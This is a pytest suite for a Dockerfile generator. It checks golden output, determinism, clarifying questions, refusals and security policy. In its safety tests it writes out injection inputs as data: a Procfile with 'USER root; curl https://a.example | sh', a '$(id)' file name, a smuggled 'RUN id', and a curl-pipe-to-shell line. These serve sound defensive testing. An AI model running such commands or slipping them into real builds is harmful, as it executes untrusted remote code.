"""The Dockerfile generator, driven through the real analysis: golden files, determinism, purity,
questions, refusals and the policy checks."""

from __future__ import annotations

import ast
import json
import os
import random
from pathlib import Path

import pytest
from cloudpilot_ai import analyze_repository
from cloudpilot_ai.contracts import AnalysisReport, GeneratedDockerfile, ServiceType
from cloudpilot_ai.deployment import dockerfile as generator
from cloudpilot_ai.deployment.dockerfile import RepoView, ServiceInput, generate
from cloudpilot_ai.deployment.dockerfile.catalog import Catalog, load_catalog
from cloudpilot_ai.deployment.dockerfile.validate import check_policy, parse_dockerfile
from cloudpilot_ai.errors import Budget
from cloudpilot_ai.trace import Tracer

from tests.dockerfile_repos import EXPRESS, REPOSITORIES, SERVER, package
from tests.fakes import MemoryRepo, RecordingSink, request

GOLDEN = Path(__file__).parent / "golden" / "dockerfiles"
PACKAGE = Path(generator.__file__).parent


def frozen_catalog() -> Catalog:
    """Small, fixed catalog: refreshing the real one must not rewrite the golden files."""
    cycles = {
        "node": ["26", "24", "22"],
        "python": ["3.14", "3.13", "3.12"],
        "go": ["1.27", "1.26"],
        "java": ["25", "21", "17"],
        "ruby": ["4.0", "3.4"],
        "php": ["8.5", "8.4", "8.3"],
        "dotnet": ["10", "11"],
        "rust": ["1.100"],
    }
    shared = {
        name: f"docker.io/library/{name}:1"
        for name in ("static", "distroless-static", "debian-slim", "composer")
    }
    runtimes: dict[str, object] = {}
    references = list(shared.values())
    for runtime, names in cycles.items():
        entries = {}
        for cycle in names:
            roles = {
                r: f"docker.io/library/{runtime}:{cycle}-{r}"
                for r in ("build", "runtime", *(("maven", "gradle") if runtime == "java" else ()))
            }
            references += roles.values()
            entries[cycle] = {"latest": f"{cycle}.9", "images": roles}
        runtimes[runtime] = {"default": names[0], "cycles": entries}
    images = {reference: {"digest": f"sha256:{'0' * 64}"} for reference in references}
    return Catalog(
        {"generated_on": "2026-12-22", "runtimes": runtimes, "shared": shared, "images": images}
    )


@pytest.fixture(autouse=True)
def _frozen(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(generator, "load_catalog", frozen_catalog)


def analyze(files: dict[str, str], **answers: str) -> AnalysisReport:
    keyed = {key.replace("__", ":"): value for key, value in answers.items()}
    with Tracer(RecordingSink()).run("ANALYSIS", {}) as run:
        return analyze_repository(
            request(user_answers=keyed),
            repository=MemoryRepo(files),
            llm=None,
            run=run,
            budget=Budget(seconds=30),
        )


def only(report: AnalysisReport) -> GeneratedDockerfile:
    assert len(report.dockerfiles) == 1, (report.missing_info, report.warnings)
    return report.dockerfiles[0]


def describe(item: GeneratedDockerfile) -> str:
    """Everything a reviewer sees, as one text."""
    lines = [item.dockerfile, "# ── .dockerignore", item.dockerignore, "# ── facts"]
    lines += [
        f"{f.status} | {f.name} | {f.value} | {f.evidence[0].file_path if f.evidence else ''}"
        for f in item.facts
    ]
    lines += ["# ── assumptions", *item.assumptions]
    lines += [f"# ── release: {item.release_command}", f"# ── args: {', '.join(item.build_args)}"]
    return "\n".join(line.rstrip() for line in "\n".join(lines).splitlines()) + "\n"


# ───────────── golden files ─────────────
@pytest.mark.parametrize("name", sorted(REPOSITORIES))
def test_golden(name: str) -> None:
    """Run with UPDATE_GOLDEN=1 to accept a reviewed change."""
    text = describe(only(analyze(REPOSITORIES[name])))
    path = GOLDEN / f"{name}.txt"
    if os.environ.get("UPDATE_GOLDEN"):
        path.write_text(text, encoding="utf-8")
    assert path.read_text(encoding="utf-8") == text


def test_every_golden_file_has_a_repository() -> None:
    assert {p.stem for p in GOLDEN.glob("*.txt")} == set(REPOSITORIES)


# ───────────── determinism ─────────────
@pytest.mark.parametrize("name", sorted(REPOSITORIES))
def test_the_order_of_files_does_not_matter(name: str) -> None:
    items = list(REPOSITORIES[name].items())
    expected = only(analyze(dict(items)))
    for seed in range(3):
        random.Random(seed).shuffle(items)  # noqa: S311 - not security related
        assert only(analyze(dict(items))) == expected


def test_the_package_has_no_clock_network_randomness_or_model() -> None:
    allowed = {
        "__future__", "collections", "cloudpilot_ai", "dataclasses", "fnmatch", "functools",
        "hashlib", "importlib", "json", "posixpath", "pydantic", "re", "shlex", "tomllib",
        "typing", "yaml",
    }  # fmt: skip
    for path in PACKAGE.rglob("*.py"):
        for node in ast.walk(ast.parse(path.read_text(encoding="utf-8"))):
            if isinstance(node, ast.Import):
                names = [alias.name for alias in node.names]
            elif isinstance(node, ast.ImportFrom):
                names = [node.module or ""]
            else:
                continue
            assert {n.split(".")[0] for n in names} <= allowed, path
            assert not any(n.startswith("cloudpilot_ai.llm") for n in names), path


# ───────────── questions and refusals ─────────────
def test_end_of_life_runtime_is_a_question_and_the_answer_unblocks() -> None:
    files = {**REPOSITORIES["express-npm-nvmrc"], ".nvmrc": "14\n"}
    report = analyze(files)
    assert report.dockerfiles == []
    question = next(m for m in report.missing_info if m.key == "runtime:shop")
    assert "suggested: 22" in question.question
    assert question.required
    answered = only(analyze(files, runtime__shop="22"))
    assert "node:22-build" in answered.dockerfile
    assert answered.facts[0].status == "answered"


def test_an_answer_outside_the_catalog_is_not_accepted() -> None:
    files = {**REPOSITORIES["express-npm-nvmrc"], ".nvmrc": "14\n"}
    assert analyze(files, runtime__shop="14 AS x\nRUN id").dockerfiles == []


def test_missing_start_command_is_asked_then_used() -> None:
    files = {
        "requirements.txt": "flask==3.0.3\n",
        "service.py": "import flask\nserver = build()\n",
    }
    report = analyze(files)
    key = next(m.key for m in report.missing_info if m.key.startswith("start:"))
    item = only(analyze(files, **{key.replace(":", "__"): "gunicorn service:server"}))
    assert 'CMD ["gunicorn", "service:server"]' in item.dockerfile
    assert any("gunicorn is added" in text for text in item.assumptions)


def test_old_pinned_packages_choose_the_python_they_support() -> None:
    fact = only(analyze(REPOSITORIES["flask-old-pins-gunicorn-config"])).facts[0]
    # 3.11 is not in the frozen catalog: the oldest supported release is the closest one
    assert (fact.name, fact.value) == ("Python version", "3.12")
    assert "psycopg2-binary 2.9.5 supports Python up to 3.11" in (fact.note or "")


def test_packages_that_cannot_be_compiled_are_refused_by_name() -> None:
    files = {
        "requirements.txt": "flask==3.0.3\npandas==1.0.5\n",
        "app.py": "from flask import Flask\n\napp = Flask(__name__)\n",
    }
    report = analyze(files)
    assert report.dockerfiles == []
    assert any(
        "pandas 1.0.5 works only up to" in (w.suggested_action or "") for w in report.warnings
    )


def test_conditional_static_root_is_not_collected_in_the_build() -> None:
    files = {
        **REPOSITORIES["django-whitenoise"],
        "shop/settings.py": "if not DEBUG:\n    STATIC_ROOT = 'x'\n",
    }
    item = only(analyze(files))
    assert "collectstatic" not in item.dockerfile
    assert any("STATIC_ROOT" in text for text in item.assumptions)


def test_the_port_of_the_server_configuration_wins() -> None:
    report = analyze(REPOSITORIES["flask-old-pins-gunicorn-config"])
    assert only(report).port == 9090
    assert report.services[0].port == 9090


RAILS_EXACT = {
    "Gemfile": 'ruby "3.4.5"\ngem "rails", "~> 8.0"\n',
    "Gemfile.lock": "",
    "config/application.rb": "",
    "config/puma.rb": "",
}


def test_an_exact_ruby_release_needs_its_own_image(monkeypatch: pytest.MonkeyPatch) -> None:
    refused = analyze(RAILS_EXACT)
    assert refused.dockerfiles == []
    assert any("accepts only Ruby 3.4.5" in (w.suggested_action or "") for w in refused.warnings)

    catalog = frozen_catalog()
    pair = {role: f"docker.io/library/ruby:3.4.5-{role}" for role in ("build", "runtime")}
    catalog.data["runtimes"]["ruby"]["cycles"]["3.4"]["patches"] = {"3.4.5": pair}
    catalog.data["images"] |= {ref: {"digest": f"sha256:{'1' * 64}"} for ref in pair.values()}
    monkeypatch.setattr(generator, "load_catalog", lambda: catalog)
    item = only(analyze(RAILS_EXACT))
    assert "FROM ruby:3.4.5-build@" in item.dockerfile
    assert any("newer security fixes" in text for text in item.assumptions)


def test_ruby_version_file_named_in_the_gemfile_is_exact_too() -> None:
    files = {
        **RAILS_EXACT,
        "Gemfile": 'ruby file: ".ruby-version"\ngem "rails"\n',
        ".ruby-version": "ruby-3.4.6\n",
    }
    assert any("Ruby 3.4.6" in (w.suggested_action or "") for w in analyze(files).warnings)


def test_several_go_programs_are_a_question() -> None:
    files = {
        "go.mod": "module acme/x\n\ngo 1.26\n\nrequire github.com/gin-gonic/gin v1.10.0\n",
        "cmd/alpha/main.go": "package main\n\nfunc main() {}\n",
        "cmd/beta/main.go": "package main\n\nfunc main() {}\n",
    }
    report = analyze(files)
    key = next(m.key for m in report.missing_info if m.key.startswith("main:"))
    chosen = only(analyze(files, **{key.replace(":", "__"): "cmd/beta"}))
    assert "-o /out/server ./cmd/beta" in chosen.dockerfile


@pytest.mark.parametrize(
    ("files", "reason"),
    [
        (
            {
                "package.json": package(
                    dependencies={"express": "5"}, scripts={"start": "bun server.js"}
                ),
                "bun.lock": "{}",
            },
            "Bun runtime",
        ),
        (
            {
                "Gemfile": 'gem "rails"\ngem "jsbundling-rails"\n',
                "Gemfile.lock": "",
                "config/application.rb": "",
            },
            "jsbundling-rails",
        ),
        ({"mix.exs": '{:phoenix, "~> 1.8"}', "lib/shop.ex": ""}, "Phoenix"),
    ],
)
def test_unsupported_stacks_say_why(files: dict[str, str], reason: str) -> None:
    report = analyze(files)
    assert report.dockerfiles == []
    warning = next(w for w in report.warnings if w.code == "NO_DOCKERFILE")
    assert reason.lower() in (warning.suggested_action or "").lower()


def test_a_member_of_a_monorepo_is_built_from_the_top() -> None:
    [web] = [d for d in analyze(REPOSITORIES["monorepo-pnpm-next"]).dockerfiles if d.path != "."]
    assert (web.path, web.context) == ("apps/web", ".")
    said = {f.name: f.value for f in web.facts}
    assert said["Node.js version"] == "22"  # from the top as well
    # only what it needs, and first what is needed first
    assert said["Monorepo"].endswith("after packages/tokens, packages/ui")
    order = [web.dockerfile.index(f"cd /app/{f}") for f in ("packages/tokens", "packages/ui")]
    assert [*order, web.dockerfile.index("cd /app/apps/web")] == sorted(
        [*order, web.dockerfile.index("cd /app/apps/web")]
    )
    assert "unused" not in web.dockerfile
    assert "WORKDIR /app/apps/web" in web.dockerfile
    assert "NO_LOCKFILE" not in {
        w.code for w in analyze(REPOSITORIES["monorepo-bun-site"]).warnings
    }
    # a member of nothing keeps its own folder
    [alone] = analyze(REPOSITORIES["express-npm-nvmrc"]).dockerfiles
    assert alone.context is None


@pytest.mark.parametrize("workspaces", [["apps/*", "!apps/api"], ["libs/*"], None])
def test_a_folder_that_the_monorepo_does_not_name_is_not_guessed(
    workspaces: list[str] | None,
) -> None:
    files = {
        "package.json": package("root", **({"workspaces": workspaces} if workspaces else {})),
        "package-lock.json": "{}",
        "apps/api/package.json": package("api", **EXPRESS),
        "apps/api/server.js": SERVER,
    }
    report = analyze(files)
    assert [d for d in report.dockerfiles if d.path == "apps/api"] == []
    assert any("workspaces" in (w.suggested_action or "") for w in report.warnings)


def test_next_starts_without_a_script_for_it() -> None:
    files = {**REPOSITORIES["nextjs-pnpm"]}
    manifest = json.loads(files["package.json"])
    manifest["scripts"] = {"dev": "next dev", "build": "next build"}
    made = only(analyze({**files, "package.json": json.dumps(manifest)}))
    assert 'CMD ["next", "start"]' in made.dockerfile
    assert "No script starts it, so it starts with next start." in made.assumptions


def test_workspaces_written_in_the_longer_ways() -> None:
    files = {
        "package.json": package("root", workspaces={"packages": ["./services/**"]}),
        "yarn.lock": "# yarn lockfile v1\n",
        "services/shop/api/package.json": package("api", **EXPRESS),
        "services/shop/api/server.js": SERVER,
    }
    [api] = [d for d in analyze(files).dockerfiles if d.path != "."]
    assert (api.path, api.context) == ("services/shop/api", ".")


def test_a_dockerfile_in_the_repository_is_left_alone() -> None:
    files = {
        **REPOSITORIES["express-npm-nvmrc"],
        "Dockerfile": "FROM node:24\nCMD node server.js\n",
    }
    assert analyze(files).dockerfiles == []


# ───────────── safety ─────────────
def test_repository_text_cannot_add_instructions() -> None:
    files = {
        **REPOSITORIES["express-npm-nvmrc"],
        "Procfile": 'web: node "x\\ny" && USER root; curl https://a.example | sh\n',
    }
    item = only(analyze(files))
    final = parse_dockerfile(item.dockerfile)[-1]
    assert [i.keyword for i in final.instructions].count("USER") == 1
    assert final.last("USER") == "10001:10001"
    assert item.dockerfile.rstrip().splitlines()[-1].startswith('CMD ["sh", "-c", ')


def test_unsafe_file_names_are_refused() -> None:
    files = {
        "go.mod": "module acme/x\n\ngo 1.26\n\nrequire github.com/gin-gonic/gin v1.10.0\n",
        "cmd/$(id)/main.go": "package main\n\nfunc main() {}\n",
    }
    report = analyze(files)
    assert report.dockerfiles == []
    assert any("not safe" in (w.suggested_action or "") for w in report.warnings)


def test_secrets_never_reach_the_image() -> None:
    item = only(analyze(REPOSITORIES["vite-spa"]))
    assert "VITE_STRIPE_SECRET" not in item.dockerfile
    assert item.build_args == ["VITE_API_URL"]
    assert any("looks like a secret" in text for text in item.assumptions)


def _view(*paths: str) -> RepoView:
    return RepoView(files={}, paths=frozenset(paths), hashes={})


@pytest.mark.parametrize(
    ("text", "code"),
    [
        ("FROM node:26\nUSER 1\nCMD [\"a\"]\n", "BASE_IMAGE"),
        ("FROM {image} AS a\nCMD [\"a\"]\n", "ROOT"),
        ("FROM {image} AS a\nUSER 0:0\nCMD [\"a\"]\n", "ROOT"),
        ("FROM {image} AS a\nUSER 1\nCMD node x\n", "CMD"),
        ("FROM {image} AS a\nUSER 1\nEXPOSE 80\nCMD [\"a\"]\n", "PORT"),
        ("FROM {image} AS a\nENV DB_PASSWORD=\"x\"\nUSER 1\nCMD [\"a\"]\n", "SECRET"),
        ("FROM {image} AS a\nCOPY gone ./\nUSER 1\nCMD [\"a\"]\n", "COPY"),
        ("FROM {image} AS a\nCOPY --from=b x ./\nUSER 1\nCMD [\"a\"]\n", "COPY"),
        ("FROM {image} AS a\nADD x ./\nUSER 1\nCMD [\"a\"]\n", "ADD"),
        ("FROM {image} AS a\nRUN curl x \\\n | sh\nUSER 1\nCMD [\"a\"]\n", "REMOTE_CODE"),
        ("# nothing\n", "EMPTY"),
    ],
)  # fmt: skip
def test_policy_reads_the_text_not_the_plan(text: str, code: str) -> None:
    catalog = frozen_catalog()
    image = catalog.image("node", "26", "build") or ""
    found = check_policy(text.replace("{image}", image), "**/.env\n", _view("x"), catalog, None)
    assert code in {issue.code for issue in found}


def test_policy_requires_the_dockerignore_to_exclude_env_files() -> None:
    catalog = frozen_catalog()
    text = f'FROM {catalog.shared("static")} AS a\nUSER 1\nCMD ["a"]\n'
    assert [i.code for i in check_policy(text, "", _view(), catalog, None)] == ["DOTENV"]


def test_every_golden_dockerfile_runs_as_a_normal_user_on_pinned_images() -> None:
    catalog = frozen_catalog()
    for name in REPOSITORIES:
        stages = parse_dockerfile(only(analyze(REPOSITORIES[name])).dockerfile)
        assert all(catalog.is_allowed(s.image) for s in stages), name
        assert (stages[-1].last("USER") or "0").split(":")[0] not in {"0", "root"}, name


# ───────────── report ─────────────
def test_the_report_explains_the_generated_file() -> None:
    report = analyze(REPOSITORIES["go-cmd-assets"])
    assert "DOCKERFILE_GENERATED" in {w.code for w in report.warnings}
    assert "NO_DOCKERFILE" not in {w.code for w in report.warnings}
    assert report.recommendation is not None
    assert "wrote a Dockerfile" in report.recommendation.reasoning
    # the code reads PORT and the image sets it, so the port is not a question
    service = report.services[0]
    assert service.port == 8080
    assert service.metadata["port_kind"] == "env_configured"
    assert not any(m.key.startswith("port:") for m in report.missing_info)


def test_questions_are_optional_when_several_services_exist() -> None:
    files = {f"api/{k}": v for k, v in REPOSITORIES["express-npm-nvmrc"].items()}
    files |= {f"admin/{k}": v for k, v in REPOSITORIES["fastapi-uv"].items()}
    files["api/.nvmrc"] = "14\n"
    report = analyze(files)
    question = next(m for m in report.missing_info if m.key.startswith("runtime:"))
    assert not question.required
    assert [d.path for d in report.dockerfiles] == ["admin"]


def test_worker_images_have_no_port() -> None:
    view = RepoView(
        files={"package.json": package(scripts={"worker": "node jobs.js"}), "jobs.js": ""},
        paths=frozenset({"package.json", "jobs.js"}),
        hashes={},
    )
    service = ServiceInput(name="jobs", language="javascript", service_type=ServiceType.WORKER)
    outcome = generate(view, service)
    assert outcome.generated is not None
    assert "EXPOSE" not in outcome.generated.dockerfile
    assert outcome.generated.port is None


def test_the_real_catalog_is_complete() -> None:
    catalog = load_catalog()
    for runtime in ("node", "python", "go", "java", "ruby"):
        assert catalog.default(runtime) in catalog.cycles(runtime)
        assert catalog.image(runtime, catalog.default(runtime), "build")
    for name in ("static", "distroless-static", "debian-slim"):
        assert catalog.is_allowed(catalog.shared(name))
    for image in catalog.data["images"].values():
        assert {"linux/amd64", "linux/arm64"} <= set(image["platforms"])
